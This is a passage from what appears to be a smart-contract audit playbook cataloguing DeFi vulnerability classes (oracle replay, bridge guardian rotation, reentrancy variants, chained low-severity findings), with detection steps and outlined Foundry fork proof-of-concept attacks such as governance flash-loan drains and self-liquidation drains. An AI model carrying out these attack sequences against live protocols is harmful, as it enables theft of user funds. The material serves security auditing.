  3. For L2 deployments: read the L2 documentation on timestamp guarantees. Arbitrum uses L1 block time (more reliable); Optimism uses sequencer timestamp (can differ from L1 by minutes).
  4. Check bridge messages that carry timestamps — are they validated against L2's local `block.timestamp`?
- **RUN-IT (PoC):** Fork Optimism at a block. `vm.warp(block.timestamp - 300)` (simulate backward timestamp). Assert timelock condition `block.timestamp >= unlockTime` is now satisfied prematurely. Assert withdrawal / unlock succeeds early.

---

### E11.7 — Reverting token in a lending path causes stuck collateral / bad-debt griefing

- **Finds:** Protocols that use tokens with conditional revert logic (upgradeable ERC-20 contracts, paused tokens, tokens where `transfer` reverts for certain address types) can have liquidation paths silently fail, leaving unhealthy positions unliquidatable and accumulating bad debt.
- **Where / trigger:** The liquidation path calls `token.transfer(liquidator, seizeAmount)` for the seized collateral. If the token is paused, blacklisted (for the liquidator), or has a revert condition (e.g., token requires KYC for certain transfer sizes), the liquidation reverts. The unhealthy position remains, and the protocol absorbs the bad debt as price continues to fall. USDC pause (rare but happened during USDC depeg 2023), USDT's `issue` / `redeem` revert for non-whitelisted addresses. More common: permissioned tokens in new RWA protocols.
- **Edge angle:** Auditors check whether a token can be paused. They miss the compound effect: a SINGLE paused token in a basket can block liquidation of all positions that include it, allowing a cascading bad-debt spiral. The "griefing" framing (attacker doesn't profit directly) misses that the attacker CAN profit by: (a) shorting the protocol token, (b) being a competing lender, (c) having already exited before triggering the pause.
- **Detection steps:**
  1. List all collateral tokens. Check each for `pause()`, `freeze()`, or `blacklist()` functions.
  2. Trace the liquidation code path. Count all external token calls. For each: what happens if it reverts?
  3. Is there a rescue mechanism for stuck collateral post-pause? If no, it's stuck.
  4. For RWA tokens: check if transfer conditions (KYC, transfer limits) can block liquidator.
- **RUN-IT (PoC):** Fork. `vm.prank(usdc.pauser()); usdc.pause()`. Try `protocol.liquidate(unhealthyPosition)`. Assert revert. Assert unhealthy position remains open. `vm.warp(block.timestamp + 1 days)`. Assert collateral value has dropped further. Assert bad debt to protocol has grown.

---

### E11.8 — Bridge/oracle guardian-set rotation timing gap (Wormhole / LayerZero DVN rotation)

- **Finds:** When a bridge's guardian/validator set rotates, there is a window between the old guardian set signing a message and the new guardian set being committed on-chain during which a message with the old signatures can be replayed or forged.
- **Where / trigger:** Wormhole guardian set updates: each guardian-set version is stored, and a message signed by the old set (even after rotation) may still be accepted if the contract accepts signatures from any valid historical guardian set. LayerZero DVN (Dec Verification Network) rotation: if the protocol uses a 1/1 DVN (only one verifier required), a guardian-set update that temporarily creates a single-signer window is exploitable. KelpDAO LayerZero April 2026 ($292M): 1/1 DVN configuration — a single DVN signer whose key was compromised enabled forging cross-chain messages. Wormhole February 2026 ($325M): signature verification bug in guardian network allowed forged messages without full quorum.
- **Edge angle:** Most bridge audits check "is threshold sufficient under normal operation." They miss: (a) the rotation handoff window; (b) whether old guardian sets are permanently valid (Wormhole stores all historical guardian sets); (c) whether a 1/1 DVN or 2/3 DVN config is enforced on-chain or just a runtime config parameter.
- **Detection steps:**
  1. Find all bridge message verification functions. Check: does it iterate over ALL valid guardian sets or only the latest?
  2. For LayerZero: grep for `IMessageLibManager`, `OApp`, `SetConfig` — check how DVN threshold is set. Is it enforced on-chain as a constant or a storage variable an admin can set to 1?
  3. Check if guardian rotation leaves an overlap window where both old and new sets are valid.
  4. Check if the same VAA / message can be submitted twice (replay — separate from replay on target chain).
- **RUN-IT (PoC):** Fork on a block where guardian set N-1 is still valid. Craft a message signed by guardian set N-1 keys (use known test keys). Submit to the bridge contract. Assert it's accepted despite guardian set N being active.

---

### E11.9 — Pull-oracle signed-payload replay (RedStone/Pyth-pull)
- **Finds:** Pull-oracle where the caller injects a signed price payload; a previously-valid signed payload is REPLAYED within the staleness window to apply a favorable price. Distinct from E5.2 (in-window selection) — this is replay of an already-valid payload nobody invalidates.
- **Where / trigger:** RedStone Core calldata-injected prices; Pyth `updatePriceFeeds` where the same VAA/payload is reusable within `MAX_DELAY`; no per-payload nonce/consumed-flag.
- **Edge angle:** reviewers confirm "freshness enforced" and stop; they don't check single-use.
- **Detection steps:** is each payload single-use (nonce/consumed) or replayable within the window? Can it be reused in a later tx/block?
- **RUN-IT (PoC):** fork; capture a signed favorable payload; replay it in a second tx within window; assert the protocol applies the stale-favorable price → over-borrow.

### E11.10 — Dependency-emitted decimals/expo mismatch (dep ≠ assumed)
- **Finds:** A dependency (oracle/token/vault) reports a value in decimals/expo the consumer assumes wrongly (8-dec feed read as 18; 6-dec token in 18-dec math; Pyth negative `expo` ignored) → 10^N valuation error. Distinct from E5.10 (feed-vs-feed); this is dep-emitted-vs-consumer-assumed.
- **Where / trigger:** hardcoded `1e18` against a dep whose `decimals()`/`expo` differs; new asset with non-18 decimals added later.
- **Detection steps:** for every dep value, read its actual `decimals()`/`expo` at runtime; compare to the consumer's scaling literal.
- **RUN-IT (PoC):** fork; use a 6-/8-dec asset; assert valuation off by 10^N → free borrow or wrongful liquidation.

### E11.11 — Double-entrypoint token dependency
- **Finds:** A token reachable via TWO addresses (proxy + legacy impl, e.g., TUSD/Synthetix sETH) where the protocol's allow/deny or accounting tracks only one → bypass of token-specific guards or double-count.
- **Where / trigger:** sweep/recover guards keyed by token address; per-address balance accounting; Compound `sweepToken` class.
- **Detection steps:** does any supported token have a second callable entrypoint? Enumerate proxy+impl pairs for each in-scope token.
- **RUN-IT (PoC):** fork with TUSD; call via the second entrypoint to bypass the single-address guard; assert protected tokens move.

### E11.12 — Returndata-bomb / gas-griefing from an external call
- **Finds:** A low-level call that copies unbounded returndata lets a malicious callee return a huge buffer to blow gas / brick a loop (liquidations, batch payouts).
- **Where / trigger:** `(bool ok, bytes memory r) = x.call(...)` storing `r` without bounds; loops over user-supplied callees; `try/catch` capturing returndata.
- **Detection steps:** find `.call`/`.staticcall` whose returndata is stored or in a loop; can a hostile callee return megabytes?
- **RUN-IT (PoC):** fork; hostile callee returns 1MB; assert the batch/liquidation reverts OOG → DoS that blocks third-party liquidations.

---

# E15 — Multi-step attack-chain synthesis over the dismissed set

> **⚠ FLOOR / GENERATOR — this is a METHOD, not a 7-item list.** The named chains E15.1–E15.10 below are EXEMPLAR SHAPES, not the catalog (the path space is combinatorial). **Always run E15.0 first.**

### E15.0 — Chain-synthesis DAG search over the FULL dismissed set (THE method)
- **Finds:** Critical exploits built from individually-sub-threshold pieces (LOW / INFO / dismissed / known / external-dep / self-harm) that compose to a victim≠attacker terminal — the class an isolating gate structurally suppresses.
- **Procedure (run, do not read):**
  1. **Enumerate** this hunt's COMPLETE dismissed set — every finding you or any prior audit marked LOW / INFO / known / won't-fix / self-harm / privileged / out-of-scope.
  2. Model each as a **node = {precondition, effect}**.
  3. Build a **directed graph**: draw edge A→B whenever A's *effect* satisfies B's *precondition*.
  4. **Search ALL paths of length ≤K (K≥4 — not just pairs)** that terminate in a state where a third party loses value.
  4a. **Bound the search (TRACTABILITY):** (a) tag each node's *effect-type* (oracle-corrupt / balance-delta / access-grant / pause / price-move / state-drift); (b) search **BACKWARD from each victim-loss terminal** (insolvency / permanent-freeze / oracle-corruption / governance-capture / drain) rather than forward from all sources — this reduces fan-out from O(N^K) to only paths that can *reach* a terminal; (c) rank and **keep only edges whose downstream effect can reach a terminal within the remaining depth** (prune dead-end branches early); (d) **cap fan-out at top-N highest-impact edges per node** (N≤5 is practical; justify if higher). Record the node count, edge count, and K chosen so coverage is auditable — an unrecorded truncation silently reintroduces a ceiling.
  5. For every candidate path, **VALIDATE end-to-end on a fork** before claiming anything.
  The seven historical chains below are shapes this search may produce — never a substitute for running it.
- **RUN-IT (PoC):** one forge fork test that executes the full path step-by-step, asserting each node's effect and a final victim-loss assertion; if any node fails, the edge was wrong — re-search.

---

> Core thesis: a dismissed LOW, an INFO, and a MEDIUM can compose into a CRITICAL. The attack-chain auditor's job is to build a directed graph where each node is a {precondition, effect} pair, connect dismissed findings, and check whether the composed chain ends in a state where a third party loses value. Validate the END-TO-END chain on a fork before claiming Critical.

---

### E15.1 — Dismissed "informational" accounting edge case chains into insolvency

- **Finds:** A rounding "info-level" issue (e.g., off-by-one in fee accrual, or `totalAssets` not accounting for dust) compounds across many transactions until the deficit exceeds a user's position, triggering a shortfall.
- **Where / trigger:** Protocols where each individual transaction has a microsecond rounding error (e.g., 1 wei per operation) that accumulates because the deficit is never written back but continues to compound. With high-frequency operations (automated vault strategies, MEV-bot-driven pools), 1 wei × 10M operations = 10M wei. If the rounding ALWAYS favors the same party (e.g., protocol always rounds fee UP against user), the aggregate harm is real. Fee-accrual functions that use `mulDiv` without specifying round-up vs round-down, or that round inconsistently between preview and actual.
- **Edge angle:** Reviewers dismiss per-transaction rounding as "dust." The chain: rounding INFO → totalAssets drift → share-price divergence → last-user underpayment → MEDIUM. The further chain: share-price drift → ERC-4626 vault used as collateral → oracle misvalues collateral → bad debt → HIGH. Three individually dismissed findings compose into a fund-loss chain. Very low competition: requires composing three distinct code surfaces.
- **Detection steps:**
  1. Collect all findings marked "Informational" or "Low" in the audit or from initial scan. Filter for accounting/rounding items.
  2. For each: what is the per-operation drift? What is the realistic operation count over 30 days?
  3. Compute aggregate drift. Does it exceed any individual user's position?
  4. Check: is the drift monotone (always in same direction)? Monotone drift = accumulates; random drift = self-corrects.
  5. Compose: does the cumulative drift affect any downstream consumer (oracle, collateral value, withdrawal queue)?
- **RUN-IT (PoC):** Fork. Loop `N = 100_000` deposit-then-withdraw cycles (use vm.deal + loop). Assert `recorded_total_assets - actual_total_assets > user_balance[last_user]`. Assert last user's withdrawal fails or under-delivers. Alternatively: Foundry invariant test with handler that loops deposits and asserts `Sigma(userBalance) == totalAssets`.

---

### E15.2 — Access control LOW + oracle LOW chains into arbitrary price manipulation HIGH

- **Finds:** A "Low" access-control gap (e.g., a public function that should be `onlyOwner` but allows any address to call it with no direct value loss) combines with a "Low" oracle that uses spot price without TWAP (no direct threat identified) — together they allow an attacker to manipulate the oracle via the public function.
- **Where / trigger:** Pattern: `setPrice(address token, uint256 price)` is gated by `onlyKeeper` but the `_msgSender()` extraction is broken (E10.3/KiloEx pattern). Separately: the oracle is spot-priced but the spot pool has normal liquidity (expensive to manipulate alone). COMPOSED: the access-control gap makes price manipulation essentially free (no liquidity movement needed). Each finding alone is Low; together they are Critical.
- **Edge angle:** This is the canonical "chain of lows" pattern. What makes it EDGE: the connection between the two bugs isn't in the same function or even the same file. The access control bug is in the forwarder/proxy layer; the oracle weakness is in the pricing module. Auditors who review each component separately never build the chain.
- **Detection steps:**
  1. Take all Low / Medium access-control issues. For each: what privileged STATE does it affect?
  2. Cross-reference: which state variables or state-modifying functions affect price oracles, liquidation thresholds, or collateral valuations?
  3. Build the DAG: node_A (precondition: call is public/weakly-gated) → effect: price variable updated. node_B (precondition: price variable set to X) → effect: borrow limit = f(X). node_C (precondition: borrow limit elevated) → effect: attacker borrows Y > collateral → protocol insolvency.
  4. Check that node_B's precondition is satisfied by node_A's effect. If yes: chain is valid.
- **RUN-IT (PoC):** Fork. Call the public/weakly-gated function to set target oracle price to 100×. Assert borrowable amount increases 100×. Assert actual borrowed > deposited collateral (undercollateralized). Assert protocol has bad debt. $-impact = amount borrowed - collateral value at real market price. Reference: FORAY attack-synthesis framework (https://arxiv.org/abs/2407.06348) — composing token-flow graphs to find non-obvious attack paths.

---

### E15.3 — Timestamp drift INFO + staleness MEDIUM chains into liquidation evasion during black swan

- **Finds:** A "no sequencer uptime check" finding (marked Medium by contest, dismissed in internal audit) chains with a "price deviation from spot is within normal range" (Info) to allow a borrower to evade liquidation during an asset crash by timing their position to survive the downtime window.
- **Where / trigger:** On L2: (a) no sequencer check means stale price is used during downtime; (b) borrower's collateral crashes 40% during the downtime; (c) protocol can't liquidate because oracle still shows pre-crash price; (d) when sequencer comes back up, collateral is so far underwater that recovery is impossible. The bad debt is now permanent. Each step alone is LOW/MEDIUM (sequencer check is a common Medium finding); composed they are HIGH (concrete bad debt to lenders).
- **Edge angle:** The temporal composition is the key: these bugs don't fire simultaneously — they fire in SEQUENCE. Standard audits evaluate whether a state is exploitable NOW, not whether a sequence of events over hours creates an exploitable state. The E15 methodology specifically adds the time dimension to chain composition.
- **Detection steps:**
  1. Find the staleness issue (no sequencer check, or staleness threshold too long).
  2. Find the worst-case price move during the longest known downtime for the target L2. (Arbitrum: 9 hours max, ETH fell ~15% over similar periods historically.)
  3. Compute: if a borrower at exactly the LTV limit enters during normal operation, and the oracle price lags behind by 15%, does the position become liquidatable? Only AFTER the lag clears. Does the clearing happen gradually (giving time to top up) or instantly (creating a wave of simultaneous liquidations)?
  4. For the gradual case: can the borrower top up cheaply (small amount) to survive until the oracle catches up? If so, the borrower can evade with very low cost.
  5. For the instant case: all at-the-limit positions become liquidatable simultaneously — liquidators can't process them all at once — bad debt accrues.
- **RUN-IT (PoC):** Fork L2. Enter leveraged position at max LTV (set oracle to mock returning pre-downtime price). `vm.warp(+9 hours)`. Mock oracle to NOT update (simulate sequencer down). Assert position is NOT liquidatable (stale price says it's fine). `vm.warp(+9 hours)`. Return oracle to real price (sequencer back up). Assert position is now deeply underwater AND that liquidating all positions simultaneously leads to failed liquidations / bad debt to lenders.

---

### E15.4 — Euler-class "missing health check" INFO + "self-liquidation is allowed" LOW chains into drain

- **Finds:** A function that doesn't call `checkHealth(account)` after modifying account state (dismissed as Info: "no direct loss") combines with a self-liquidation allowance (dismissed as Low: "user can only harm themselves") to enable the Euler attack pattern: create synthetic insolvency, self-liquidate at a premium, drain reserves.
- **Where / trigger:** Money-market / lending protocols. Node A: `donateToReserves(amount)` or any function that burns collateral-side tokens without burning debt-side tokens, and doesn't call `checkHealth()` afterward. Node B: `liquidate(violator)` where `violator` can be the same address as `liquidator` (or a related address the attacker controls). Node C: liquidation discount (typically 5-10%) means the liquidator receives more collateral-equivalent value than they pay to clear the debt. Composed: A creates artificial insolvency → B extracts the discount → repeat until reserves depleted.
- **Edge angle:** Post-Euler (2023), auditors CHECK for `donateToReserves` patterns. But new variants appear: (a) fee-claiming functions that burn accrued interest tokens without proportionally reducing debt; (b) governance-controlled parameter changes (changing liquidation threshold) that can be triggered by an attacker with enough governance tokens; (c) roundingdown in `previewRedeem` that creates tiny per-position shortfalls, accumulated across N positions. The under-hunted variant: the "function added post-audit" is the canonical source of this bug class. Read git diff between last audit and current code.
- **Detection steps:**
  1. Find every function that modifies `eToken` balance (or equivalent collateral token) without simultaneously modifying `dToken` balance (or equivalent debt token) in lockstep.
  2. For each: does `checkHealth(account)` or `require(isHealthy(account))` execute AFTER the modification?
  3. Check if `liquidate(violatorAddress)` has `require(violator != msg.sender)`. If absent: self-liquidation is possible.
  4. Read git log / PR history for the most recent 6 months. Any new "cleanup" or "utility" function added post-audit?
- **RUN-IT (PoC):** Fork. Create attack account A (violator) and attack account B (liquidator), both attacker-controlled. Call `donateToReserves(A, amount)` — assert A is now in shortfall without `checkHealth` reverting. Call `liquidate(B, A, debtAmount)` — assert B receives `debtAmount * (1 + bonus)` in collateral value while paying only `debtAmount`. Assert profit > 0. Loop to drain reserves. Reference: Cyfrin Euler deep dive (https://www.cyfrin.io/blog/how-did-the-euler-finance-hack-happen-hack-analysis); Olympix Euler post (https://olympixai.medium.com/eulers-197m-collapse-shows-why-invariants-matter-more-than-audits-451da9026e12).

---

### E15.5 — Dismissed "griefing" DOS + state-transition LOW chains into fund locking for all users

- **Finds:** A "griefing" vector (marked Low/Info because "attacker gains nothing") compounds with a "state machine can get stuck" finding (marked Low because "admin can recover") — composed, an attacker can permanently lock third-party funds with no recovery path.
- **Where / trigger:** Common pattern in bridges, yield aggregators, cross-chain protocols. Node A: a single malicious user can cause a batch or queue to halt (e.g., a reverting token transfer, a failed external call, or a zero-amount edge case that causes division-by-zero). Node B: there is no queue-skip, no per-user isolation, no admin bypass — recovery requires redeploying or pausing entire protocol. Composed: attacker intentionally triggers Node A → all users in the queue/batch are stuck — their funds are inaccessible. The attacker may have shorted the protocol token to profit from the reputational damage.
- **Edge angle:** "Griefing" findings are systematically dismissed on Immunefi v2.3 ("attacker has no direct gain"). The E15 chain reveals: (a) the attacker can gain INDIRECTLY (short position, competitor protocol, MEV extraction of the recovery transaction); (b) the victim is a THIRD PARTY (other users in the queue), satisfying the victim gate. The state-machine stuck LOW is dismissed because "admin can fix it" — but admin recovery takes hours, during which user funds are inaccessible. For some protocols (vaults during high-volatility), hours of inaccessibility IS the damage.
- **Detection steps:**
  1. Find all "griefing" or "DOS" findings from any prior audit or initial scan.
  2. For each: identify the third-party victims (users who lose access to THEIR funds).
  3. Model the attacker's INDIRECT profit: if users can't withdraw during a 20% market drop (because griefing holds the withdrawal queue), the attacker who shorted gains proportionally to the lock duration.
  4. Check: is the stuck state admin-recoverable? How long does admin recovery take? Is there a 48h timelock on the recovery action? (A 48h timelock on an emergency fix during a market crash = 48h of guaranteed price exposure for locked users.)
  5. If attacker's indirect profit > griefing cost: it's no longer griefing — it's economic extraction.
- **RUN-IT (PoC):** Fork. Register a revert-on-transfer token (or attacker contract) as the "stuck" user. Trigger the queue. Assert all other users' withdrawal attempts revert. `vm.warp(+48 hours)` (admin timelock). Assert during this window, `market_price` drops (use Chainlink historical feed on fork). Compute dollar loss to locked users: `sum(userBalance[i] * priceAtLock - userBalance[i] * priceAfter48h)`.

---

### E15.6 — NFT / position ID collision LOW + accounting LOW chains into stealing another user's position

- **Finds:** Two accounting bugs — one in ID generation (IDs can collide under specific conditions) and one in ownership verification (protocol checks owner at entry but not at execution time) — compose to allow stealing another user's position.
- **Where / trigger:** AMM / yield protocols that use sequential NFT position IDs. If IDs can be predicted or recycled after a position is closed (e.g., a burned ID is reused), an attacker can front-run position creation to claim the ID. Combined with a separate bug where `ownerOf(id)` is checked at beginning of a multi-step function but not at the time of value extraction (TOCTOU): attacker transfers NFT between the check and the extraction. Uniswap V3 position NFTs: each position has a unique uint256 `tokenId`. If a protocol wraps V3 positions and reuses IDs after `burn()`, the attack is possible.
- **Edge angle:** TOCTOU with NFT positions is not a classic "reentrancy" so it doesn't trigger reentrancy tools. The ID collision + TOCTOU must both exist simultaneously — neither is exploitable alone, so each is dismissed individually. Very low competition because the composition requires reading the ID generation code, the ownership check, and the multi-step function all together.
- **Detection steps:**
  1. Find `tokenId` generation: is it monotone incrementing (safe from collision) or based on a hash of user-controlled inputs (potential collision/prediction)?
  2. Find all functions that check `ownerOf(tokenId)` or `_isApprovedOrOwner`: is the check at the TOP of the function before any external calls?
  3. Does ANY external call between the ownership check and the final state update allow the token to be transferred? (Reentrancy or callback-based transfer.)
  4. Can IDs be recycled? If a position is burned, is its ID ever reused?
- **RUN-IT (PoC):** Fork. Victim creates position (gets tokenId=42). Attacker front-runs by: (a) predicting tokenId=42 (if predictable), or (b) burning the previous 42 (if recyclable). In the victim's `withdraw(42)` call, attacker re-enters via callback to transfer position 42 before final accounting. Assert attacker receives victim's funds.

---

### E15.7 — "Informational" missing event + state-sync LOW across upgradeable proxy chains into post-upgrade drain

- **Finds:** A proxy upgrade without emitting a migration event (Info finding) combined with a state variable that is not re-initialized in the new implementation (Low: "will be initialized by admin eventually") creates a post-upgrade window where the protocol operates with zero-valued critical parameters.
- **Where / trigger:** Upgradeable proxies (UUPS, Transparent) where the new implementation has a new storage slot for a critical parameter (e.g., liquidationThreshold, interestRateModel address, guardian address) that is NOT included in the `initialize()` function of the new implementation and NOT re-set by admin immediately after upgrade. During the window between upgrade and admin reset, the parameter defaults to `address(0)` or `0`, breaking a critical invariant. Pattern: the E9 "between-ops lifecycle window" (E9 is a separate parent covering proxy/init generally; E15.7 is the CHAIN version where this is composed with a second finding to produce a critical outcome).
- **Edge angle:** The Info "no event emitted" finding is typically dismissed as cosmetic. The Low "uninitialized state variable" is dismissed as "admin will fix it." The CHAIN is: upgrade → default zero address → liquidations disabled (liquidationThreshold = 0 means every position is liquidatable) → attacker front-runs with massive borrow → admin sets correct threshold → attacker is already underwater but drained protocol. The window can be extremely short (one block) but in practice it's minutes (admin scripts take time).
- **Detection steps:**
  1. Read upgrade history / README to understand what parameters changed between implementation versions.
  2. In the new implementation's `initialize()` or `reinitialize()`: list all state variables. Are any missing from initialization that are present in the old version?
  3. Check: what happens if each missing parameter is `address(0)` or `0`? Does it disable a safety check?
  4. Model the one-block window: what is the maximum extractable value if the safety parameter is zero for 1 block?
- **RUN-IT (PoC):** Fork at the block of the upgrade transaction. In the next block (simulate admin hasn't acted yet): read the critical parameter value (should be zero/null). Call the function that depends on it. Assert the safety check is bypassed. Assert extraction is possible. Compare extracted value to realistic "admin reaction time" (typically 1-5 minutes = 5-25 Ethereum blocks).

---

### E15.8 — ≥3-node chain template (the pair-limit fix)
- **Shape:** rounding-INFO (E7) → share-price drift (E4) → vault-token-as-collateral mispricing (E10.4) → bad debt to a lending market (E8). Four dismissed/low pieces, one Critical terminal.
- **Why it matters:** v1's named chains were all 2-node; real solo-Criticals are usually 3–4 node. Force the search to depth K≥4.
- **RUN-IT (PoC):** fork; (1) drive the rounding to accumulate measurable drift; (2) show share price diverges from real assets; (3) the lender prices the vault token off that share price; (4) borrow > backing; assert lender bad debt. Assert at each hop.

### E15.9 — Governance fast-path chain (Beanstalk class)
- **Shape:** flash-loanable voting power (LOW: "no economic stake") + same-block propose→execute / emergencyCommit (LOW: "governance is trusted") → instant malicious-proposal drain in ONE tx.
- **Detection:** is voting power read from a flash-loanable balance/LP at proposal time? Is there ANY same-block or sub-timelock execution path (`emergencyCommit`, `executeProposal` w/o delay)?
- **RUN-IT (PoC):** fork; flash-borrow gov token → `propose(maliciousDrain)` → `emergencyCommit` in the same tx → assert treasury drained, flash loan repaid, net profit > 0. (Beanstalk $182M.)

### E15.10 — Cross-domain timing chain
- **Shape:** L1 parameter/upgrade change visible in the timelock queue (INFO) + stale L2 price relay or L2-config lag (LOW) → sandwich the cross-domain update across the relay delay.
- **Detection:** map every parameter that changes on one domain and is consumed on another; what is the relay/finality delay between them? Is there a window where the two domains disagree?
- **RUN-IT (PoC):** fork both L1 and L2 at a pinned block; on L1 queue `setLiquidationThreshold(newLT)` via the timelock; while the relay is in-flight (simulate relay delay with `vm.warp`), on L2 call `borrow()` at the pre-change (more permissive) threshold; assert `borrowedValue > collateralValue * newLT` (position is undercollateralized under the incoming rule) and `assertGt(balanceOf(attacker), principal)` (attacker extracted more than deposited); confirm the relay later delivers the new LT, locking in the undercollateralized borrow.

---

## Cross-cutting notes

- **E10 × E11 overlap:** E10.1 (flash-loan TWAP/spot gap) requires the external oracle to return a manipulable value — that's the E11 adversarial dependency assumption. The E11 oracle children (E11.1 minAnswer, E11.5 Pyth conf) become amplifiers for E10 attacks. When writing a chain (E15), always check if an E11 finding provides the "adversarial oracle input" that enables an E10 seam exploit.
- **E15 × E10 overlap:** E15.2 (access control LOW + oracle LOW → Critical) is essentially an E10.3 (trusted forwarder) chain. Document explicitly in E10.3 child that if the protocol has BOTH a forwarder bug AND a spot-price oracle, the composed severity is Critical.
- **E15.4 (Euler chain) → also look for in E8 (money-market specials):** The missing `checkHealth` pattern is also covered in E8's self-liq/seize rounding children. Cross-reference: if E8's reviewer finds a missing-health-check, escalate immediately to E15.4 chain to check for composable drain.
- **Missing surface (new in 2025):** Uniswap v4 hook-to-hook composition — a hook on pool A calling pool B's hook mid-swap — is now a first-class child, E10.15.

---

# W2-A9-v2 — E12 + E14 + E13 (v2 upgraded)
# Agent: W2-A9 | Parents covered: E12, E14, E13
# v2 changes: floor clauses on all three; E13 re-scoped + 4 new children; E14.5 split + 4 new children; E12.4/E12.5/E12.8 deepened; E14.7/E14.8 deepened
# Children before→after: E12: 8→8 (3 deepened) | E14: 9→13 (split+4 new, 2 deepened) | E13: 9→13 (4 new)

---

## E12 — Read-only / cross-protocol / hook reentrancy (NON-crowded variants)

> **Why this cluster is under-hunted:** Classic single-function reentrancy is aggressively Slither-scanned; every warden on Code4rena runs it. The variants below either (a) involve a *view* function that holds no lock because it "can't modify state," (b) span two different entry-points with mismatched guards, or (c) exploit protocol-B reading a stale snapshot while protocol-A is mid-transaction. None of these are flagged by Slither's `reentrancy-eth` detector. Competition is thin precisely because the victim function looks non-exploitable in isolation.

> **⚠ FLOOR, not ceiling.** Before the children below, run the GENERATOR for THIS target: enumerate EVERY hook-bearing token standard accepted as deposit/collateral/reward on this target (ERC-777 tokensToSend/tokensReceived, ERC-1155 onERC1155Received/Batch, ERC-721 onERC721Received, ERC-3156 onFlashLoan, ERC-4337 paymaster postOp/validateUserOp, Uniswap V4 beforeSwap/afterSwap hooks) AND every view/read function consumed as an oracle or pricing source across protocol boundaries (get_virtual_price, totalAssets, convertToAssets, pricePerShare, getRate, getPoolTokens). Build the cross-product of {hook-bearing standard} × {unguarded view oracle consumer} and hunt every entry not named below. The children are exemplar depth-aids proven on real exploits — NEVER the complete surface. A clean child list ≠ a clean method; keep hunting variants not listed here including: Balancer read-only reentrancy (getRate/getPoolTokens mid join/exit), Vyper `@nonreentrant` compiler-malfunction (Curve July 2023 $70M), Uniswap V4 hook reentrancy, cross-chain callback reentrancy (lzReceive/ccipReceive), and ERC-4337 paymaster callbacks.

---

### E12.1 — Curve LP `get_virtual_price` read-only reentrancy consumed by lending oracle

- **Finds:** Lending/collateral protocol prices a Curve ETH pool LP token using `get_virtual_price()`; attacker manipulates that value during `remove_liquidity`'s ETH transfer callback → undercollateralized borrow or spurious liquidation
- **Where / trigger:** Any protocol that (a) calls `ICurvePool.get_virtual_price()` to price LP collateral AND (b) accepts Curve ETH-base pools (stETH/ETH, ETH/USDT, TriCrypto) as collateral; also wstETH pools on L2s. Look for `get_virtual_price` used in price feeds, collateral factor calculations, or liquidation health checks.
- **Edge angle:** The vulnerable function is a `view` — it has no `nonReentrant` guard because it doesn't write state. Most auditors skip view functions entirely for reentrancy. The *victim* is not the Curve pool but the downstream oracle consumer; the bug manifests across a protocol boundary. CertiK's own audit of dForce disclaimed Curve as "out of scope" — so the cross-protocol seam is exactly where reviews stop. MakerDAO, Enzyme, Abracadabra, TribeDAO, Opyn were all at risk (ChainSecurity post-mortem).
- **Detection steps:**
  1. `grep -r "get_virtual_price\|lp_price\|virtual_price" src/ --include="*.sol"` — find every caller
  2. For each caller: does it feed into a `collateralValue()`, `healthFactor()`, `liquidationPrice()`, or borrowing limit? If yes, tag it.
  3. Check whether the Curve pool being integrated holds native ETH (not WETH): `pool.coins(i) == 0xEeee...eeee`. ETH pools use `raw_call(msg.sender, ...)` during removal — the callback window exists.
  4. Inspect `remove_liquidity` / `remove_liquidity_one_coin` in the relevant Curve pool: during the ETH raw_call, is total LP supply already decremented while balances are not yet updated? (Answer for stETH/ETH pool: yes — balances high, supply low → `get_virtual_price` returns inflated value.)
  5. Confirm no Curve-level reentrancy lock is active during the callback (pre-v2 pools on Ethereum mainnet and most L2 deployments of stETH/ETH lack the `@nonreentrant` on `get_virtual_price`).
  6. Trace whether the lending protocol's price-check is also reachable as a *write* (borrow, deposit, liquidate) during the callback window.
- **RUN-IT (PoC):** Foundry fork on Ethereum mainnet (block where dForce was exploited ≈ 16,584,829):
  Assert: `balanceBefore + stolen > balanceBefore`. Use `vm.prank(attacker)` + `pool.remove_liquidity(amount, [0,0])` to trigger the ETH fallback.

**Sources:** https://www.chainsecurity.com/blog/curve-lp-oracle-manipulation-post-mortem | https://quillaudits.medium.com/decoding-dforce-protocol-read-only-reentrancy-exploit-quillaudits-c012aed4d666

---

### E12.2 — Cross-function reentrancy: inconsistent `nonReentrant` coverage (Penpie pattern)

- **Finds:** Function A has `nonReentrant`; function B — which shares accounting state — does not; a callback via external contract re-enters B while A is in-flight → inflated reward claim or double-credit
- **Where / trigger:** Protocols where permissionless external "markets," "strategies," or "vaults" can be registered and then called back during harvest / reward accounting. Look for: `batchHarvestRewards`, `claimRewards`, `_harvestAll`, `redeemRewards` that call external market contracts WITHOUT `nonReentrant`, while a sibling `depositMarket` / `stakeFor` has the guard.
- **Edge angle:** Slither reports missing guards on *individual* functions but does not cross-check that sibling functions sharing state have consistent coverage. The gap is structural, not syntactic. Penpie had `depositMarket` guarded and `batchHarvestMarketRewards` unguarded — the inconsistency is the bug, not the absence. Reviewers see the guard on one function and stop checking.
- **Detection steps:**
  1. List all functions calling external untrusted contracts (permissionlessly-registered markets, strategies, tokens).
  2. For each such function, record: does it have `nonReentrant`?
  3. For each function WITHOUT the guard: identify all state variables it reads (balances, share totals, reward accumulators).
  4. Find ALL other functions that write those same state variables. Check if any of them ARE guarded — that's the asymmetry.
  5. Model the reentrant call chain: external contract's callback → re-enter the unguarded function → state change before first function resolves → profit.
  6. Check whether the protocol allows permissionless market/strategy registration (no whitelist) — this eliminates the privileged-precondition disqualifier.
- **RUN-IT (PoC):** Foundry fork on Arbitrum mainnet (Penpie block ~138,000,000):

---

### E12.3 — ERC-777 `tokensToSend` / `tokensReceived` hook reentrancy in ERC-4626 vaults

- **Finds:** ERC-4626 vault using an ERC-777 underlying asset: `deposit()` mints shares before completing the token transfer (or vice versa) → reentrant `tokensReceived` hook inflates shares or double-mints; `withdraw()` burns shares after transfer → reentrant `tokensToSend` hook double-withdraws
- **Where / trigger:** Any ERC-4626 or vault-like contract where `asset()` is an ERC-777 token (e.g. imBTC, ZRX wrapped). Look for `_mint(shares)` before `SafeERC20.safeTransferFrom` in `deposit`, or `_burn(shares)` after `transfer` in `withdraw`. Also applicable to any yield optimizer / compounder that wraps these assets.
- **Edge angle:** ERC-777 tokens look like ERC-20 tokens — `balanceOf`, `transfer`, `approve` all work identically. Auditors check "is this ERC-777?" but only on the obvious integration points; they miss vaults that accept them as deposits. OpenZeppelin's ERC-4626 *base* correctly implements CEI to defend against ERC-777, but custom vault implementations often reorder operations for gas or clarity reasons.
- **Detection steps:**
